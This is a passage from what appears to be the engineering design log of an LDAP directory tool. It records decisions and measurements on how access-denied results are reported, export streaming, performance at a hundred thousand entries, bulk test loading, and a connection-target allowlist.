  because one probe could not be sent would be worse than one that answers as it
  always did.
- **`undetermined` is a status, and the SPA's default case stopped saying
  "same".** The old default rendered any unrecognised status as agreement, so
  the enum value this change adds would have been displayed as "these match" by
  an older client. `docs/COMPATIBILITY.md` promises that new enum values are
  safe to fall through; falling through to the one claim that is never safe to
  invent is not what that means.
- **What this still cannot see.** An attribute denied on *both* sides is in
  neither read, so no row exists and nothing prompts a probe. `referenced-by`
  has the same shape and no equivalent fix: a search that returns fewer entries
  looks exactly like a directory with fewer entries, and "nothing points at this
  entry" is what somebody reads before deleting it. Neither is addressed here.

### 2026-09-10 — what a hidden entry is allowed to be called

- **"An entry deleted while a group went on naming it" was a verdict the
  product could not reach.** The membership walk lists members whose entry it
  could not read, and the panel rendered that list in red as deletions. A member
  the bind may not see answers a read exactly as a deleted one does — servers
  refuse access by saying "no such object", on purpose, so that refusing does
  not disclose what is there. Somebody auditing who can reach a system was being
  told a member was gone while they were still in the group.
- **Unlike the comparison, this one cannot be detected.** A Compare recovers the
  difference for an *attribute*; there is no equivalent for an *entry*, and the
  conformance suite now pins that both cases return the same result code. So the
  fix is to stop claiming: the panel names both causes, asserts neither, and is
  a warning rather than an error, because one of the two is benign.
- **The field keeps the name `dangling`.** Renaming a response field is a major
  bump under docs/COMPATIBILITY.md, and the name is defensible once the
  description says what it means — the reference dangles from this session's
  view, which is all the server told us.
- **The tally says whose directory it is counting.** An entry hidden from the
  bind is never examined and an attribute hidden from it lands under "do not
  hold", both indistinguishable from a smaller directory. That is lower stakes
  than the membership case — somebody hunting a typo finds fewer typos — so it
  is a sentence under the numbers rather than machinery.
- **The harness gained a member inside the hidden subtree.** cn=auditors names
  cn=svc-alder, which is in ou=services, so a delegated bind meets a member it
  cannot read without any test having to invent one. It was added to auditors
  rather than to a new group because the seeded entry count and the cn=everyone
  expansion are asserted elsewhere and should keep their numbers.

### 2026-09-10 — counting what cannot be seen

- **`numSubordinates` is the one hidden thing in the product that is directly
  countable.** Some servers publish it, they compute it themselves, and the
  access rules do not filter it — so the gap between it and the children a bind
  can enumerate is exactly what that bind may not see. Measured before it was
  built: 389 DS tells a delegated account there are three children while it can
  enumerate two, and OpenLDAP does not publish the attribute at all.
- **That difference is read from the entry, never from the server's name.** Rule
  8. Where the count is absent the tree says nothing rather than guessing, and
  the conformance case skips with the reason rather than asserting a vendor.
- **A truncated listing reports nothing.** The gap there is paging, and calling
  it access would turn "there is more here" into "somebody is hiding this" —
  which is a worse error than the one being fixed, because it invents a
  restriction that does not exist.
- **"Nothing names this entry, so deleting it would leave no reference
  dangling" was a conclusion the search could not support.** referenced-by
  returns the referring entries this session can see; one hidden by the access
  rules is missing from it exactly as one that does not exist is. It now says
  "nothing this session can see names this entry", which is the claim the search
  actually makes. There is no equivalent of the numSubordinates trick here — a
  search that returns fewer entries looks exactly like a directory with fewer
  entries.
- **The harness gained a reference out of the hidden subtree** rather than a new
  entry: cn=svc-alder names uid=user0001 as its manager, so a delegated bind is
  told three referrers where the administrator sees four, and the seeded entry
  count other tests assert stays at 320.

### 2026-09-10 — designing for a hundred thousand entries

- **The target is "works to 100,000 entries, and degrades honestly beyond".**
  Not "streams anything": bounded work with the bound stated is the instinct the
  rest of the product already runs on, and it covers the overwhelming majority
  of real directories.
- **The tally was the one feature the old caps made useless at that size.** It
  stopped at 10,000 entries because every entry was held at once, and a
  directory large enough for an attribute to have drifted is exactly the one too
  large to hold. Measured against 100,321 real entries: the whole directory
  tallies in 5.4 seconds and 5.8 MB, reporting truncated false. At the old cap
  the same question could only be answered about a tenth of it.
- **Counting incrementally is what made that possible, not a bigger number.**
  The fold keeps a map of distinct values rather than entries, so memory follows
  how many different values there are and not how many entries hold them. The
  pathological case is an attribute that identifies entries rather than grouping
  them: tallying `uid` across 85,000 entries cost 14 MB and the interface
  already says such a tally is a list rather than an answer.
- **The cap became a time bound and moved to 250,000.** Raising a maximum is
  additive under docs/COMPATIBILITY.md — a client that sends the old 10,000
  still works.
- **What a search costs was measured and left alone.** One search at the
  documented maximum of 10,000 entries takes a working set of roughly 300 MB,
  and repeating it plateaus around 330-380 MB rather than climbing, so it is the
  allocator holding freed spans and not a leak. It is disproportionate and worth
  fixing, but the default is 100, the maximum is a deliberate ceiling, and
  nobody reads ten thousand rows — so it is recorded here rather than rushed.
- **The bulk data is not in the harness.** It was generated, loaded, measured
  against, and discarded; the seeded 320 entries other tests assert are
  untouched. A permanent large fixture would slow every conformance run for a
  measurement taken rarely.

### 2026-09-11 — streaming the LDIF export

- **The export is rendered a page at a time and sent as it goes.** Building the
  document first meant holding every entry, every record and the rendered bytes
  at once, which is why it stopped at ten thousand entries — and "the output is
  code" is a promise about a directory, not about the first tenth of one.
  Measured: 39,338 entries render to a 14 MB document in 4.2 seconds using 18 MB
  of working set, where the old code spent 43 MB on ten thousand.
- **The entry count and the truncation warning moved to the end.** Neither is
  known until the search finishes, so a streamed export cannot put them at the
  top. This is a better answer than the one it replaces rather than a concession:
  a file that ends with its own summary is one you can tell arrived whole, and a
  count in the header of a download that died halfway is a lie the reader has no
  way to detect. docs/COMPATIBILITY.md now says the comment preamble may move
  while the records may not.
- **The Ansible export stays bounded, because its ordering is global.** It sorts
  parent first across the whole result, so it cannot emit anything until it has
  everything — `ldap_entry` will not create a child under a parent that does not
  exist yet. That is a real difference between the two exports and not an
  oversight; the limit stays at ten thousand and the reason is here.
- **The LDIF export never sorted, and now the suite says why that is safe.**
  Both target servers return a subtree parent first, which is what makes an
  unsorted export re-importable. It was an unstated assumption; it is now a
  conformance case, and the day a server stops honouring it the export will have
  to sort and give up streaming.
- **A streamed response cannot fail with a status code.** Once the first byte is
  out the status is fixed, so an error partway through is written into the
  document as a comment saying the file is incomplete and must not be restored
  from. The first page is fetched before anything is sent, so "no such entry"
  and "nothing matched" are still proper HTTP answers.
- **The context outlives the handler, and the fake now knows it.** A stream
  writer runs after its handler returns, so `defer cancel()` cut the export off
  at its first page. The unit tests passed anyway because the fake ignored the
  context it was given; it honours it now, and reintroducing the deferred cancel
  fails two of them. A real directory found this and a fake should have.

### 2026-09-11 — the schema answers the same question once

- **`Requirements` was recomputed for every entry in a search response**, with
  the same input each time. It walks the superclass chain, canonicalises every
  attribute name into two maps and sorts both — about two fifths of the
  allocation in building a response, measured, and a third of the time.
  A thousand people in one directory have the same object classes; they were
  paying a thousand times for one answer.
- **It is memoised on the schema rather than in the handler.** The editor, the
  object tables and the comparison all ask the same question, so caching where
  the answer lives fixes it once. A parsed schema is read-only and shared by
  every request on a session, so the cache is guarded by a mutex and the
  concurrency is a test rather than an assumption.
- **The key is folded and sorted**, because the answer depends on the set of
  classes and not on the order an entry happened to list them in or on how the
  server spelled them. Two entries differing only that way share one
  computation. The key space is the distinct class combinations in a directory,
  which is dozens.
- **Measured end to end**, same harness and same query, a search returning ten
  thousand entries: 2.46 s and 388 MB before, 1.22 s and 328 MB after. Twice as
  fast for sixty megabytes less.
- **What remains is the materialisation itself**, and it is left alone. The
  response holds every entry, converts each into the wire types and marshals the
  lot, so ten thousand entries still cost something like 265 MB. Streaming that
  would mean a JSON array written incrementally and a client that reads it that
  way — a change to the contract, for a ceiling the interface defaults to a
  hundredth of. The benchmark that found this is committed, so the next person
  starts from a number rather than a guess.

### 2026-09-12 — operational is not read-only

- **Reported by the first operator to test Alder against a real directory:**
  "a lot of operational attributes don't show on Alder for 389ds by default,
  they should be discovered and easy to set (for example nsAccountLock)", and
  "same for OpenLDAP and attributes linked to module ppolicy". Both were true,
  and the cause was one confusion.
- **USAGE says where an attribute lives; NO-USER-MODIFICATION says who owns
  it.** 389 DS declares nsAccountLock as `USAGE directoryOperation` with no
  NO-USER-MODIFICATION: the server keeps it and the server also expects an
  administrator to set it. The same is true of accountUnlockTime, of aci, and of
  an OpenLDAP ppolicy pwdAccountLockedTime. Alder's schema layer already had
  both flags and got them right; everything above it read only the first.
- **So an account could not be locked from Alder at all.** Operational
  attributes are in no object class, the editor's list of what could be added
  was `must` plus `may`, and an entry that had never been locked showed no sign
  that it could be. There was nothing to type into.
- **The offer is discovered, never listed.** `SettableOperational` is every
  attribute type the server declares as directoryOperation and does not flag,
  read from the published schema. No attribute name appears in Alder's source,
  so a directory with an overlay nobody here has heard of gets the same
  treatment as one we tested against.
- **dSAOperation is excluded, and that distinction earns its keep.**
  namingContexts and supportedControl are operational and unflagged too, but
  they belong to the server rather than to an entry; offering them on a person
  would be noise. Measured before choosing: OpenLDAP declares 12 dSAOperation
  attributes and 389 DS 10, and dropping them is what turns a useless list into
  a usable one.
- **The entry view had been asserting something false.** Every operational
  attribute sat under "Operational — the directory owns these". That is right
  for entryUUID and wrong for nsAccountLock, and it is the sentence that told an
  operator not to try. It splits on readOnly now.
- **The harness gained the ppolicy overlay**, because without it OpenLDAP
  declares no settable operational attribute that means anything on a person and
  half the report could not be tested. With it: pwdAccountLockedTime, pwdReset,
  pwdPolicySubentry, pwdStartTime, pwdEndTime. The conformance case names the
  lock attribute per server and asserts the same thing about both — that the
  schema's declaration predicts what the server accepts.

### 2026-09-12 — the outline, and why it is not LDIF

- **Asked for by the operator testing Alder:** "having LDIF is quite flat when
  plaintext, maybe have something that outputs the file as a hierarchy". A flat
  list of three hundred records does not tell you the shape of what you
  exported, which is often the thing you opened it to find out.
- **It could not have been indented LDIF.** RFC 2849 gives a leading space its
  own meaning — it continues the line above — so a tree drawn with indentation
  stops being a document anyone can import. The choice was between a format that
  is almost LDIF and quietly broken, and plainly something else. It is plainly
  something else, and the first line of every outline says so.
- **It shows where entries sit and never what they hold.** Only the DN, the
  structural class and a count of what is below. That makes the sensitive and
  operational questions that the other exports have to answer disappear rather
  than be answered: there is nothing in the file to withhold.
- **Bounded, where the LDIF export streams.** A record is complete on its own,
  so LDIF can be sent as it is read. A tree cannot be drawn until the last entry
  has arrived, because the entry that decides whether a node is a leaf may be
  the last one to come back. The same reason the Ansible export is bounded, and
  the limit stays at ten thousand.
- **Siblings are sorted rather than left in server order.** A shape is compared
  against the shape it had last week, so two outlines of an unchanged directory
  have to be the same bytes; a test reverses the input and asserts the output
  does not move.
- **Parents are found through the dn package, never by cutting at the first
  comma.** `cn=Liddell\, Alice` is one component, and the harness has that entry
  so shortcuts get caught. It is in the golden files.

### 2026-09-12 — YAML, and no YAML library

- **Asked for so a subtree can be opened in an editor and read.** LDIF is flat;
  YAML nests, folds and colours, which is most of what "view it in VS Code"
  means. It sits between the two exports that already existed: the outline has
  the shape and no values, LDIF has the values and no shape.
- **No dependency was added.** Section 10 says ask before adding one, and this
  did not need asking because it did not need a library: the Ansible renderer
  has emitted YAML by hand since M4. Its scalar encoder moved to
  `internal/yamlenc` so there is one implementation rather than two that agree
  today, and the twenty Ansible golden files are the proof the move changed
  nothing.
- **Every scalar is double-quoted, values and keys alike.** It is the only YAML
  style with a complete escape mechanism, and it is what stops `no` becoming
  false, `0755` becoming an octal number and a bare `y` becoming true. A test
  pins those three, and a real YAML parser reads the golden files back to check
  the values survive.
- **Every attribute is a list, even single-valued ones.** An LDAP attribute
  holds a set. A renderer that collapsed the common case would give the document
  a shape that depended on its data, so a reader would need both paths and a
  diff would show a type change the day a second value appeared.
- **A value that is not printable UTF-8 gets YAML's `!!binary` tag** rather than
  being passed off as a string, so an editor does not pretend it is readable.
- **Nothing reads it back, and the file says so.** A YAML document full of
  directory content looks like something you could apply. Alder imports LDIF,
  which has a specification and a changetype; adding a second import format
  would mean a second reconciler and a second set of ways to be subtly wrong.
- **It is bounded, not streamed.** Same reason as the outline: a tree cannot be
  nested until the last entry has arrived.

### 2026-09-12 — the last claim, and the one that cannot be detected

- **referenced-by answers "what would break if I deleted this" with a search,**
  and a search returns what this bind may see. A referring entry hidden by the
  access rules is absent from the result exactly as one that does not exist is.
  Measured on both servers: the administrator finds four referrers of
  uid=user0001 and the delegated account three, with no error, no truncation and
  no control to tell that from a directory which really has three.
- **There is nothing to detect, and that is the difference from the
  comparison.** A Compare recovers absent-from-denied for an attribute on an
  entry you can already read. No operation says "your search would have matched
  something you may not see". So this is pinned rather than fixed, and the
  interface says what it is scoped to.
- **The scoping applies to a list with entries in it, not only to an empty
  one.** The empty case was corrected when the tree work landed: "nothing this
  session can see names this entry". The non-empty case carries the same risk
  and was still presenting a bare count -- acting on three references you can
  see is no safer when there is a fourth you cannot -- so the count now carries
  the same qualification.
- **It is said always, because it is always true.** There is no cheap test for
  whether a session is restricted; numSubordinates answers that for the children
  of one container, which is not the question a subtree search asks. A line that
  appears only sometimes would be read as a warning about this entry rather than
  as a fact about the answer.

### 2026-09-12 — streaming the search response

- **The search response is written as it arrives, and the contract did not
  move.** The entries go out first and the fields that are only known once the
  search has finished — `truncated`, `cookie`, `took` — go out last. JSON gives
  an object's members no order, so a client decoding the body sees the same
  document it saw before; `api/openapi.yaml` is untouched. This was expected to
  need a contract change and did not, which is why it is worth recording.
  Measured at the documented maximum of 10,000 entries, over a real socket:
  peak live heap 120.5 MB before and 24.1 MB after, 158 MB allocated per request
  before and 34.6 MB after. That is the 300 MB working set the 2026-09-10 entry
  recorded and left alone.
- **The page loop moved out of the driver and into the handler.** Streaming the
  writing alone would have saved the marshalled document and nothing else: the
  driver fills whatever `Limit` it is given by accumulating pages, so asking it
  for ten thousand entries put ten thousand entries in memory one layer down.
  The handler now asks for one page and asks again. `internal/directory` is
  unchanged — the driver still fills a limit when something wants it filled, and
  the tally, the exports and the reference lookups all still rely on that.
- **A failure after the first byte leaves the document unterminated.** The
  status code is settled by then and `SearchResponse` has no field for an error,
  so the choices were a closed object holding half the entries — which no client
  could tell from a complete answer — or a body that fails to parse. It fails to
  parse, and carries a trailing comment naming the failure and the count, which
  is the same instinct as the LDIF export's "do not restore from this" footer.
  Both the first page and the schema are fetched before anything is sent, so
  every failure a search normally has is still a proper status code.
- **64 KB of write buffer, because the 4 KB one the server hands out costs 15%.**
  Every time it fills, the bytes cross a pipe to the connection goroutine and
  come back as a chunk of their own; a fifteen-megabyte answer crosses it nearly
  four thousand times. Measured back to back at ten thousand entries: 387 ms
  through the 4 KB buffer, 328 ms through the wider one.
- **The wall-clock difference is not established, in either direction.** Ten
  thousand entries, materialised against streamed, measured back to back on the
  same laptop: 309 ms against 328 ms in one sitting, 366 ms against 483 ms in a
  noisier one, and 977 ms against 877 ms in a third -- streaming the faster of
  the two that time. The sign does not hold between sittings, so the difference
  is below what this machine can resolve and none of these figures should be
  quoted as a cost. Chunked framing and ten calls into the driver instead of one
  do cost something real, and the benchmark's client de-chunks the body inside
  the same process, which no real client does; if that ever shows up above the
  noise, the number to attack is the chunk framing. What is not in doubt is the
  memory: peak live heap of 17.6 MB against 123.5 MB, on a path whose default is
  a hundred entries and whose maximum nobody scrolls.
- **The benchmark had to serve over a real socket to say anything true.** The
  in-memory transport the handler tests use collects the whole response before
  handing back any of it, so a streamed body measured through it looks exactly
  like a materialised one and the client's copy of the document lands in the
  heap being measured. Through it the change read as 2x; over a socket it is 5x.
  Peak live heap is sampled rather than read at the end, because by the time the
  request returns the collector has had the whole response back either way.
- **The fake gained `driverPaging`.** Its `pageSize` models a server, and a
  server sits below the `Session` a handler talks to: without a knob that puts
  the driver's own page loop back on top, a handler asking for ten thousand
  entries at once is handed one page of a thousand and measures as frugal as one
  that asks page by page. Two of the guards are worthless without it.

### 2026-09-12 — loading a hundred thousand entries offline

- **Bulk mode is a second harness state, not a bigger seed.** `task compose:up`
  still produces exactly the 320 entries the conformance suite counts;
  `task compose:bulk -- N` tears that down and builds a harness that also holds
  N generated filler entries under `ou=bulk,dc=alder,dc=test`. Keeping them in
  one harness was the obvious shape and the wrong one: the fixtures are
  deliberate and asserted on, the filler is volume, and a suite that could not
  tell them apart would start failing for reasons nobody chose.
- **The measurement it exists for.** 100,000 entries over LDAP took 863 s into
  OpenLDAP and 790 s into 389 DS. Offline, the same generated file takes 45 s
  and 58 s, and the whole of `task compose:bulk -- 100000` -- generate the file,
  rebuild both containers, load them, seed the 320 fixtures over LDAP as usual,
  count what arrived on each -- is 299 s. At 15,000 entries it is 125 s and 61 s
  against 3 s and 5 s. Scale work had been spending most of its wall clock
  waiting for `ldapadd`, which is a bad reason not to measure something.
- **OpenLDAP's load happens in the container entrypoint, because that is the
  only moment slapd is stopped.** `slapadd` writes into the mdb files directly
  and refuses to run against a live server; slapd is PID 1, so stopping it at
  any later point stops the container. That is also why `compose:bulk` recreates
  the containers rather than adding to a running harness — and it is honest
  about it, since a directory that has been bulk loaded is not the directory the
  suite runs against.
- **389 DS needed a backend of its own, because its import replaces rather than
  appends.** Both `dsctl ldif2db` and the online import task overwrite the whole
  contents of the backend they are pointed at, so importing filler into
  `userRoot` would have deleted the 320 fixtures — the one thing bulk mode must
  not do. The filler therefore lands in a second backend chained under the
  seeded suffix by `nsslapd-parent-suffix`, so a client still sees one tree and
  only the throwaway half is ever replaced. This is a genuine vendor divergence
  and it is now written down in the harness README's table with the others.
- **The 389 DS import is started by adding a task entry over LDAP, not by
  `dsconf`.** `dsconf` lives in the 389 DS container and the script driving the
  load does not; the entry under `cn=import,cn=tasks,cn=config` is what `dsconf`
  creates anyway. It also keeps the harness's existing habit of configuring 389
  DS over LDAP as `cn=Directory Manager`, which is how an operator without
  `dsconf` to hand would do it.
- **The mdb map size is raised for the load and only for the load.** Measured,
  `slapd.conf`'s 256 MB does hold 100,000 filler entries -- in 230 MB of it, so
  the next size anyone asks for fails partway with `MDB_MAP_FULL` and leaves a
  half-loaded directory that nothing announces. The entrypoint raises it offline
  in bulk mode to a sparse 8 GB, so the default harness keeps the map size its
  configuration actually states rather than inheriting a number chosen for a
  measurement.
- **The filler is generated on demand and never committed.** A hundred thousand
  entries is about 40 MB. `test/compose/seed/gen` grew a `-bulk` flag rather
  than gaining a second binary, and it writes fixtures or filler in one run,
  never both: `task seed` is the committed, CI-checked output, `-bulk` writes a
  gitignored file whose first line says it is not seed data.
- **The load is checked by counting both servers, not by trusting exit codes.**
  This earned itself immediately: the first working version rebuilt the harness
  image between the seed step and the bulk step, which left the running OpenLDAP
  container out of date against its own image, so the next `docker compose run`
  recreated it and silently discarded the database that had just been loaded.
  Every command had exited 0. What said otherwise was OpenLDAP reporting 100,006
  entries where 389 DS reported 100,321.
- **The fixtures are still loaded over LDAP in bulk mode.** Loading them offline
  too would have been faster and would have quietly changed what they are, since
  `slapadd` runs neither the overlays nor the access rules an LDAP write goes
  through. Bulk mode adds volume beside the fixtures; it does not produce a
  different set of them.
- **Seeding now waits for the credential, not for the port.** Dropping `--build`
  from the bulk task's seed step made a latent harness race reproducible: 389
  DS's container entrypoint starts `ns-slapd` and *then* connects to it over
  `ldapi` to replace `nsslapd-rootpw` with `DS_DM_PASSWORD`, so between those
  two moments the server answers searches, passes its own healthcheck, and
  rejects `cn=Directory Manager` with "Invalid credentials". `seed.sh` waited on
  an anonymous base search, which goes green inside that window. It now also
  waits for `ldapwhoami` to succeed with the credentials it is about to use.
  This bug predates bulk mode and could have hit `task compose:up` and CI at any
  time; what made it worth catching is that the window is short enough for the
  next run to pass and for nobody to look again.

### 2026-09-12 — what the tree exports were costing

- **Found by running the two previous changes against each other.** The bulk
  harness exists to measure at scale and the streamed search had just landed, so
  Alder was pointed at a real 100,321-entry directory. The streaming held up --
  a 44 MB search response at 82 MB of resident memory, the whole directory
  exported as 40 MB of LDIF for 23 MB -- which left the two bounded exports as
  the only materialising paths, and the YAML one holding 113 MB of live heap for
  an 8 MB document.
- **The bound stays. What went was everything held twice.** A tree cannot be
  nested until its last entry has arrived, so neither tree export can stream the
  way the LDIF export does; that is not the part that was expensive. Ten
  thousand entries were being indexed twice -- once into a map from folded DN to
  entry, again into a map from folded DN to node -- and every DN was parsed
  twice more while rendering, once to find the parent and once to find the RDN
  to print, when the caller had handed over a parsed DN to begin with. The RDN
  and the parent key are now taken from that parsed DN when the node is made,
  and the attributes ride on the node rather than in a second index.
- **The document is written as it is drawn.** `outline.WriteTo` and
  `outline.WriteYAML` take an `io.Writer`, and the handlers hand them the
  connection. `Render` and `RenderYAML` remain as the string forms, so the
  golden tests still compare exactly what a caller gets. Unlike the search and
  the LDIF export there is no window where a failure arrives after the status
  code: the tree is complete before the first byte goes out, and everything that
  can fail has already happened.
- **Measured, at ten thousand entries, with the LDIF export as the control.**
  YAML: 83.4 MB allocated and 1.79 M allocations became 17.3 MB and 380 k, and
  peak live heap above the fixture fell from 43.9 MB to 14.6 MB. The outline:
  25.3 MB and 890 k became 11.4 MB and 370 k. The streamed LDIF export, which
  this change does not touch, reads the same before and after, which is what
  says the numbers are the exports and not the bench.
- **`io.WriteString` to a wrapper without a `WriteString` method is a copy.**
  Writing in small fragments to avoid `Fprintf` made it *worse* at first --
  1.17 M allocations became 1.51 M -- because `io.WriteString` found only
  `Write` on the error-latching wrapper and converted every fragment with
  `[]byte(s)`. Giving the wrapper a `WriteString` method took it to 470 k. The
  same trap caught the values: `WriteScalar(w, string(v))` escapes to the heap
  once per value, which is why `yamlenc` grew `WriteScalarBytes`.
- **`yamlenc` has tests now.** Its package comment claimed "one implementation
  with one set of tests" while having none -- the escaping was only ever
  exercised through the Ansible and outline goldens. It now has three entry
  points sharing one `escapeOf`, which is a drift risk that did not exist
  before, and a test that pins all three against each other. Verified by
  breaking the bytes path alone: thirteen subtests fail.
- **Timing is not claimed.** The exports got faster in every run, by a third or
  so, but this machine put a 30% spread on the same benchmark across sittings
  while the allocation figures stayed put. The allocation and heap numbers are
  the ones worth quoting.

### 2026-09-12 — the allowlist, the ceiling, and the plan

- **Three documentation statements were wrong, and the fix is a test.**
  `SECURITY.md` said "Pre-1.0" through four 1.x releases; `docs/COMPATIBILITY.md`
  dated the search-streaming change to 1.4.0 when it shipped in 1.3.1; and the
  same document had promised since 1.0 that flags keep their
  "environment-variable equivalents" when there were none. All three are one
  failure -- a sentence true when written with nothing watching it -- so
  `cmd/alder` now reads the release manifest and fails when a document names a
  version this repository is not at. Prose cannot be checked automatically; the
  version number in it can, and that is what went wrong each time.
- **Every flag reads `ALDER_<FLAG_NAME>`, in twenty lines of stdlib.** The
  promise was the useful half, so it was made true rather than deleted.
  Environment and not a file: a container is how Alder is run. The flag wins
  over the environment, because something typed on a command line was typed on
  purpose. An unparseable value refuses to start rather than silently leaving a
  security setting at its default.
- **`--allowed-targets` turns "anyone who can reach the endpoint can point Alder
  at any host" from a property of the network into a decision.** It was always
  written down in `SECURITY.md`; now it is adjustable. Off by default, because
  Alder is normally run beside the directory by the person who owns both and a
  mandatory allowlist would be a configuration step before the first useful
  screen.
- **Enforced in `CreateSession`, before `Connect`.** The target arrives in a
  request body, so a check the browser makes is not one; a check after the dial
  is after the thing being restricted. A malformed target stays a `400` whether
  or not a list is configured, so turning the allowlist on changes which
  destinations are reachable rather than which inputs parse. `403` with a new
  `target_not_allowed` code, distinct from `forbidden` so a client can tell
  "this deployment will not go there" from "the directory said no".
- **Matching is equality of the normalised host and port, and there is no
  substring test anywhere in the package.** Case folded, trailing dot removed,
  IPv4-mapped addresses unmapped, zones refused, brackets handled, `ldap://`
  and `ldaps://` accepted with their default ports, and credentials in a URL
  refused outright rather than parsed and discarded -- by then they would have
  been written into a configuration file. Alder does not resolve before
  matching, so an entry naming a host permits whatever that name resolves to;
  said out loud in `SECURITY.md` rather than implied.
- **`--max-in-flight` is a ceiling, not a rate limiter.** Alder has no users of
  its own to account to, so a per-caller quota would be keyed on nothing. 64 by
  default, because the tree browser fires several requests per expansion and a
  low number would queue an ordinary session against itself.
- **A disconnected client does not stop the work it asked for, and that is now
  written down rather than assumed.** Measured: a streamed search stops, because
  the write fails; an abandoned tally served ninety more pages and stopped only
  when it ran out of entries. fasthttp does not cancel a request's context when
  the peer goes away -- tried, and it does not. What contains it is the
  per-operation timeout and the concurrency cap; a real fix needs connection
  state tracked outside the handler, and the test says so.

- **The plan is not a second diff engine, and the property that matters is that
  it hands back the records.** Alder could already preview one change exactly,
  because the LDIF in the dialog is rendered from the record `Apply` receives.
  What was missing was the question above it. `POST /api/v1/plan` answers it,
  and `items[].record` is the value `changeset/apply` takes -- not a description
  of it. A plan that described what would happen, and an apply that worked it
  out again from the same input, would agree right up until they did not.
- **`reconcile` moved out of `internal/api` into `internal/plan`, and both call
  it.** The import handler has reconciled content records against live entries
  since it was written; the planner needs the same answer. Two implementations
  of "what would have to change to make this entry match this record" is exactly
  how a plan and an apply come to disagree, so there is one.
- **Drift is a keyed fingerprint of what the decision depended on, not a
  snapshot and not a timestamp.** A snapshot would be large, would travel to the
  browser and back, and would carry attribute values the API withholds
  everywhere else. The key is random per process, so a baseline is meaningless
  to another Alder and does not survive a restart -- the same rule as the
  session store. A sensitive attribute contributes whether it is set and how
  many values it has, never the bytes.
- **The fingerprint covers only the attributes the change touches.** A baseline
  over the whole entry would refuse a change because somebody edited an
  unrelated attribute, and an operator refused for irrelevant reasons learns to
  bypass the check.
- **The dependency list travels inside the token, and the first version did
  not.** A reconciled change is planned from an add naming `cn` and `mail` and
  applied as a modify of `mail` alone, so a verifier that re-derived the list
  from the record it was handed fingerprinted a different set and called every
  reconcile stale -- caught by the end-to-end test, not by reasoning. The names
  are in the MAC as well as in front of it, so narrowing the list invalidates
  the token rather than narrowing what is checked.
- **Every baseline in a set is checked before the first change runs.** A
  changeset stops at its first failure, so finding at change twelve that the
  directory had moved would leave eleven applied against assumptions nobody
  rechecked. This is knowable in advance, which is the same reason the whole set
  is validated up front.
- **The test rig now builds its server through `NewServer`.** It used to be a
  struct literal, on the grounds that `NewServer` constructs an LDAP driver and
  a test has no directory. The cost was that every field `NewServer` set and the
  rig did not was invisible to tests: the concurrency gate and the planner were
  both nil in every test written to exercise them, and both suites passed.

### 2026-09-12 — the disconnect fix that does not exist, and the plan over HTTP

- **The mechanism named in the previous entry does not work, and now there is a
  test saying so.** That entry said a real fix for "an abandoned request keeps
  working" needed fasthttp's `ConnState`, a map from connection to cancel
  function, and the keep-alive distinction between idle and closed. All of that
  was built. It cancels nothing.
- **fasthttp serves a connection from one goroutine, so while a handler runs
  nothing is reading the socket.** `ConnState` does fire on close and the
  connection identity is stable -- both checked -- but the notice arrives after
  the handler has returned. Measured: the close was reported 537 ms after the
  hangup, by which time the abandoned tally had served 97 more pages and
  finished on its own. The two candidate signals are now both eliminated by
  measurement rather than by reading: `RequestCtx` implements `context.Context`
  and its `Done` is not closed on disconnect either.
- **What remains is a watchdog reading the socket underneath fasthttp,** which
  would take the bytes of a pipelined request from the server that needs them.
  For a signal whose absence is already covered by a thirty-second timeout and a
  concurrency ceiling, that is the wrong trade, so Alder does not do it and the
  code says why.
- **The finding is pinned as a test rather than only as prose.**
  `TestFasthttpReportsNoDisconnectWhileAHandlerRuns` asserts that the close
  notice arrives too late to be useful. If fasthttp ever changes, that test
  fails, and the failure message says the cancellation has become worth
  building. A limitation nobody re-checks is a limitation forever.
- **The plan is now driven over HTTP against both servers, not only through the
  planner.** The endpoint, the JSON, the record coming back and the apply
  reading a baseline out of it were covered by a fake, and a fake agrees with
  whatever it was written beside. The new cases start the real API server with
  the real driver, connect over LDAPS with the harness CA the way every other
  case does, plan, hand the plan's own record back to `/changeset/apply`, and
  check the directory. The drift case lets the suite's own session play the
  other administrator in between. Verified by dropping the baseline from what is
  handed back: the refusal test fails, which is what says it is testing the
  mechanism rather than something incidental.

### 2026-09-12 — the paths that were never measured

- **Three of them, and only one was fine.** The tree exports had just been
  measured and fixed; these are the rest. The inventory came out as designed:
  a hundred thousand entries tallied for 4.7 MB of peak heap above the fixture,
  ten thousand for 0.5 MB, which is the folding-as-it-arrives claim holding. The
  playbook export and the comparison did not.
- **The comparison parsed every DN six times.** Comparing two groups of a
  hundred thousand members took 1.73 s and 19.6 M allocations to produce a few
  hundred rows. Keying a value means parsing it as a DN, and the code reached
  the single-value case by wrapping the value in a slice and taking the first
  element back out; it then did that twice to build the membership maps, twice
  more in the emit loops, and twice again in the equality check that runs
  before all of it. Each side is now keyed once, positionally, and those keys
  are what both the equality check and the listing read: **0.36 s and 6.4 M**.
- **It also kept working after there was nothing left to emit.** The emit
  function stopped appending at the limit but the loops ran on to the end of a
  hundred thousand values, keying every one of them for a row that could not be
  produced. Both passes now stop when the limit is reached, and the left-hand
  membership set is built only if the first pass left room for a row that needs
  it.
- **`sameAttributeValues`, `sameDNSet` and `normalisedDNs` are gone,** replaced
  by `comparisonKeys` and `sameKeySets` over the shared keys. `sameKeySets`
  clones before sorting: the key slices are positional, and sorting them where
  they lie would have left the listing reporting values on the wrong side.
- **The playbook export was the worst of any path, and the fix was one line of
  the renderer.** `Playbook` indented the tasks by running `strings.Split` over
  the whole document -- a slice header for every line of thirty megabytes --
  and building a second indented copy before sending it. Walking the lines with
  `strings.Cut` holds one line at a time: **62.0 MB of peak heap becomes 49.5 MB
  and 211 ms becomes 141 ms**, better on both counts.
- **The playbook export is not streamed, and that is a measured choice.**
  Handing it to the connection the way the tree exports now are takes peak heap
  further, to 32.5 MB, and costs 300 ms against 141 -- a stable 2x, reproduced
  across three runs of ten each, unlike the search timing that would not hold
  its sign. The tree exports got faster because the change removed work; this
  one only changes delivery, so the chunked framing shows up net. Recorded here
  rather than taken quietly: 17 MB of peak heap is available whenever it is
  worth 160 ms.
- **What still materialises is `EnforceTasks`,** which builds the whole task
  document as one string before any of it can be indented. That is the deeper
  fix and it is not done; the number to attack is the 78 MB the streamed variant
  still allocates.
- **The benchmark cannot prove the inventory holds no entries.** The fake hands
  out slices of a fixture that is live for the whole run, so an endpoint that
  retained every entry would measure the same as one that dropped each page.
  What the figures do show is that nothing *derived* grows with the directory,
  which is the part that was in doubt.
- **A conflicting pull request now says so.** `pull_request` workflows run
  against a merge commit GitHub builds from the two branches; when they conflict
  there is no such commit, so none of them run -- ci included -- and the pull
